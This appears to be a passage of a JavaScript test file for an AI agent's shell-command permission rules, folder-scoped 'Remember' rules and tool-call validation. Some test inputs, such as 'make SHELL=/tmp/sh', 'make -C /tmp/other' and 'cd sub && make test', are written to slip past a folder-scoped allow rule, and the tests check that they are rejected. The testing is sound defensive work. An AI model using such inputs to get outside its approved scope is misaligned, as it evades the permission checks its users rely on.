    const rule = remembered(command);
    assert.deepEqual([rule.pattern, rule.exact, rule.folder], [command, true, cwd], command);
    const profile = normalizeProfile({ id: "own", name: "Own", rules: [{ ...rule, action: "allow" }] });
    assert.deepEqual([inside(profile, command), inside(profile, `${command} more`)], [true, false], command);
  }
  assert.equal(rememberRuleFor("run_shell_command", { command: "python3 tool.py a" }), null, "no folder given");
  assert.equal(remembered("git commit -m x").pattern, "git commit *");
});

test("in the sandbox, Remember on a tool that runs what its folder says holds in that folder only", () => {
  const cwd = `${HOME}/Projects/a`;
  const inside = (profile, command, at = cwd, files = OPEN) => matchRules(profile, "run_shell_command", { command, ...(at ? { cwd: at } : {}) }, { homeDir: HOME, files })?.action === "allow";
  for (const [command, pattern, again] of [["make -j4", "make *", "make test"], ["npm run build", "npm run *", "npm run lint"], ["pytest tests/a.py", "pytest *", "pytest -k x tests/b.py"], ["just sync -a", "just sync *", "just sync x"], ["bun test a", "bun test *", "bun test b"], ["cmake -B build", "cmake *", "cmake --build build"], ["pip install x", "pip install *", "pip install y"]]) {
    const rule = rememberRuleFor("run_shell_command", { command, cwd });
    assert.deepEqual([rule.pattern, rule.folder], [pattern, cwd], command);
    const profile = normalizeProfile({ id: "own", name: "Own", rules: [{ ...rule, action: "allow" }] });
    assert.deepEqual([inside(profile, command), inside(profile, again), inside(profile, command, "/tmp/other"), inside(profile, command, null)], [true, true, false, false], command);
    assert.equal(rememberRuleFor("run_shell_command", { command }), null, `${command}: no folder, nothing to remember`);
  }
  const make = normalizeProfile({ id: "own", name: "Own", rules: [{ kind: "command", pattern: "make *", action: "allow", folder: cwd }, { kind: "command", pattern: "cd *", action: "allow" }] });
  for (const command of ["make -C /tmp/other", "make -C/tmp/other", "make --directory=/tmp/other", "make -f ~/x.mk", "make -sC/tmp/other", "make -sf/tmp/Makefile", "make SHELL=/tmp/sh", "cd sub && make test"]) assert.equal(inside(make, command), false, command);
  assert.equal(inside(make, `make -C ${cwd}/sub`), true);
  const linked = { open: () => true, home: HOME, at: (file) => (file === `${cwd}/out` ? ["/tmp/other"] : file === `${cwd}/in` ? [`${cwd}/sub`] : []) };
  assert.deepEqual([inside(make, "make -C in", cwd, linked), inside(make, "make -C out", cwd, linked)], [true, false]);
});

// --- settled calls --------------------------------------------------------------------

test("a settled call has checked types inside too, is for one tool, and names a surface that can exist", () => {
  const schema = { properties: { command: { type: "string" }, secret_env: { type: "object", additionalProperties: { type: "string" } } } };
  for (const secret_env of [{ X: ["n"] }, { X: { a: 1 } }]) assert.throws(() => settleCall("run_shell_command", { command: "a", secret_env }, schema), { code: "INVALID_CALL" });
  assert.deepEqual(settleCall("run_shell_command", { command: "a", secret_env: { X: "n" } }, schema).secret_env, { X: "n" });
  const ui = { properties: { id: { type: "string" }, target: { type: "object" } } };
  for (const surface of [" app:x", "APP:x", "App:x", "app: x", "app:x ", "app:", "", ["app:x"], "app:x"]) assert.throws(() => settleCall("os_semantic_ui", { id: "a", target: { surface } }, ui), { code: "INVALID_CALL" }, JSON.stringify(surface));
  for (const target of [{ surface: "desktop" }, { surface: "shell:system_overlay" }, { surface: "experience_overlay" }, { surface: "app:org.example.App", appId: "org.example.App" }, { appId: "org.example.App" }]) assert.ok(settleCall("os_semantic_ui", { id: "a", target }, ui));
  const call = settleCall("run_shell_command", { command: "a" }, schema);
  assert.equal(isSettled(call, "run_shell_command"), true);
  assert.equal(isSettled(call, "run_privileged"), false);
  assert.equal(settleCall("run_shell_command", call, schema), call);
  assert.throws(() => settleCall("run_privileged", call, { properties: { argv: { type: "array" } } }), { code: "INVALID_CALL" });
});
